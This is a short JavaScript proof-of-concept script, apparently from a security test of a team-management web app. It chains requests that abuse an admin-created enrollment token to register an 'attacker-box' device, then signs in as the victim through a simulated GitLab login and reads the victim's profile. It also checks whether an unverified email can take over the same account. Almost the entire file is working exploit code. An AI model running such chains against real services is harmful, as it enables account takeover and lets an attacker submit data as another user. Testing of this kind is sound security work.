import { rq, glSignIn, load, save, sameOrigin, ex } from './lib.mjs'
const st = load()
const c = st.TA.cookie
const r = await rq('POST','/api/team/admin/people',{headers:{...sameOrigin,cookie:c},json:{name:'Victim',email:'victim@example.test',team:'alpha'}})
console.log('A2 create:', r.status, r.text)
const tok = r.j.token
const e = await rq('POST','/v1/enroll',{json:{token:tok,label:'attacker-box'}})
console.log('A2 attacker enrolls with that token:', e.status, e.text.slice(0,70))
const s = await glSignIn({sub:'sub-victim',name:'Real Victim',email:'victim@example.test',email_verified:true,groups:[]})
console.log('A2 victim GitLab signin:', s.cb.status, s.cb.headers.location)
const meta = await rq('GET','/api/team/meta',{headers:{cookie:s.cookie}}); console.log('victim meta:', meta.text)
const prof = await rq('GET','/api/team/profile',{headers:{cookie:s.cookie}}); console.log('victim profile:', prof.text)
// attacker device can submit data as victim
st.victim = {cred: e.j.credential}; save(st)
// unverified email variant for a stranger with same email
const s2 = await glSignIn({sub:'sub-x',name:'Stranger',email:'victim@example.test',email_verified:false,groups:[]})
console.log('unverified same email signin:', s2.cb.status, s2.cb.headers.location, !!s2.cookie)
